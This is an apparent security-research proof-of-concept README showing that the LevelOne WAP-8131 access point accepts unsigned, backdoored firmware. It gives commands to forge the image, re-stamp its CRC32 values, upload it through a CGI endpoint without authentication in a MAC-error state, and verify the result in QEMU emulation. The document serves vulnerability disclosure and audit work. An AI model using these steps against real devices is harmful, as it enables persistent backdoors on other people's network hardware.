# PoC — LevelOne WAP-8131 (B02-03): unsigned firmware accepted by the vendor update chain

Everything here works on scratch copies; the firmware file under `downloads/` is only read.
Environment (Tsinghua server): `export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH`
(needs `7z`, `ubireader_extract_images`, `unsquashfs`, `mksquashfs` ≥ 4.4, `qemu-system-aarch64`,
`qemu-aarch64`, `bwrap`, `clang` + `lld`, `curl`).

## 1. Unpack (read-only)

```sh
poc/unpack.sh <work> /home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_02/levelone/WAP-8131-V1-S-Build20221116092728-EN.zip
```

## 2. Forge the update file

```sh
poc/forge_evil_image.sh <work>
```

`<work>/poc/evil_restamp.ubin` (sha256 `1c886a92654314de972bc92d73379ea4bcfdad9062855ac98d686f0df51fbac0`) differs
from the vendor image in exactly two sections: `ubi` (rootfs SquashFS rebuilt with the extra init
script `backdoor/etc/init.d/fwsign_poc`, transplanted into the vendor UBI image with all UBI headers
untouched) and `u-boot` (one byte of the banner string). Both FIT CRC32 values are re-stamped.
`evil_badcrc.ubin` (sha256 `518ce77d0af6bd8584398fc4adf7b5232fa73ad15fb2dd3cc554b411c3dab0c4`) has the
same payload changes with the CRC32 nodes left stale. The build is deterministic (fixed timestamps).
Tools: `fit.py` (FIT parse/forge), `ubi.py` (UBI layout/transplant), `dis.py` (capstone helper).

## 3. Deliver it as the browser does

```sh
curl -F 'file=@evil_restamp.ubin;type=application/octet-stream' \
     'http://<device>/cgi-bin/sys_mamage?opcode=5&reset=1'
# HTTP/1.1 200 OK  {"result":"0","devip":"192.168.188.253"}
```

No cookie is needed in the MAC-error state (session check at `parentcgi 0x4280` is skipped when
`macmanage authmac` does not answer `OK`); in the normal state add the admin `stork` cookie.

## 4. Emulation

### Level 2 — vendor `dumpimage -c` under qemu-user (≈ 1 min)

```sh
poc/emu/l2_dumpimage_check.sh <work> "<work>/x/zip/WAP-8131-V1-S-Build20221116092728-EN (2).ubin" \
                              <work>/poc/evil_restamp.ubin <work>/poc/evil_badcrc.ubin
```
Runs the unmodified vendor binary for the device states it distinguishes (sysfs gates absent /
`sec_auth` present, with and without a reachable `kernel` MTD partition / QFPROM `authenticate` = 1).
Stand-ins: bind-mounted files for the sysfs nodes, `lab/proc_mtd`, `shim.c` (LD_PRELOAD, answers only
`MEMGETINFO`). Recorded output: `emu/evidence/l2_dumpimage_check.log` — exit code 0 (= check passed)
for the vendor image and both forged images in the first two states; with `authenticate` = 1 the vendor
tool crashes (SIGSEGV, exit 139) on every image while parsing `SW_ID` of the `sbl1` section, so that
branch is unverified. `shot.py` needs an absolute output path: pass `$PWD/image`.

### Level 1 — full system (≈ 2.5 min per session, one VM at a time)

```sh
poc/emu/prep_kernel.sh <work>          # Debian arm64 netboot kernel + matching modules (once)
poc/emu/l1_fullsystem.sh <work> <work>/emu/out-A <work>/poc/evil_restamp.ubin 1   # forged, reset=1
poc/emu/l1_fullsystem.sh <work> <work>/emu/out-B <work>/poc/evil_badcrc.ubin 1    # forged, stale CRC32
poc/emu/l1_fullsystem.sh <work> <work>/emu/out-C "<work>/x/zip/WAP-8131-V1-S-Build20221116092728-EN (2).ubin" 0   # vendor image, keep settings
```
`pack.py` builds an initramfs from the vendor rootfs plus `/lab` (`vm.py` drives QEMU, waits for the
vendor web server, sends `GET /` and the multipart upload). Decisive console lines are the
`LAB-FLASH …` records of the instrumented flash utilities, e.g. session A:

```
LAB-FLASH mtd stdin: 606208 bytes, md5=b77c2b12deb0c36da5dcb0cafbc35b7e                  <- attacker's u-boot -> 0:APPSBL
LAB-FLASH ubiformat -f /tmp/ubi-9fd737….bin: 29622272 bytes, md5=17e1d36bf3e3e45a6c5e82807f1ecc01   <- backdoored rootfs -> "rootfs"
Upgrade completed
```

Lab stand-ins inside the VM (`emu/lab/watch`, all on the guest side, vendor binaries untouched):
`/tmp/sysinfo/board_name` = `ap-cp01-c1`; kernel `mtd.ko` + a stand-in `/proc/mtd` and
`/sys/class/mtd/*/writesize`; logging wrappers (`mtd.wrap`, `ubiformat.wrap`) that record their
arguments and the MD5 of the data, then run the vendor binary (`*.real`), which fails only because
QEMU has no MTD device; `/sbin/sysupgrade` output mirrored to the console. QEMU has no IPQ6018 machine,
no NOR/NAND, no TrustZone/QFPROM and no valid vendor MAC.

### Evidence (`emu/evidence/`)

| File | Content |
|---|---|
| `l1_run_A_forged_restamp_reset1.txt`, `l1_run_B_forged_stalecrc_reset1.txt` | transcripts of sessions A and B (host request/response + guest console, verbatim lines) |
| `l1_run_C_vendor_keepsettings_console.txt` | guest console of session C |
| `out-*_console.log`, `out-*_result.json`, `out-*_http_response_body.txt`, `out-*_curl_command.txt`, `out-A_qemu_command.txt` | raw session records |
| `l2_dumpimage_check.log` | Level-2 run of the vendor `dumpimage -c` (4 scenarios × 3 images) |
| `forge.log` | output of `forge_evil_image.sh` (sha256 of the vendor and forged files) |

`emu/mktranscript.py` and `emu/mkshots_emu.py` regenerate the transcripts and the two emulation
screenshots from these files; `mkshots_static.py` renders the three static screenshots.
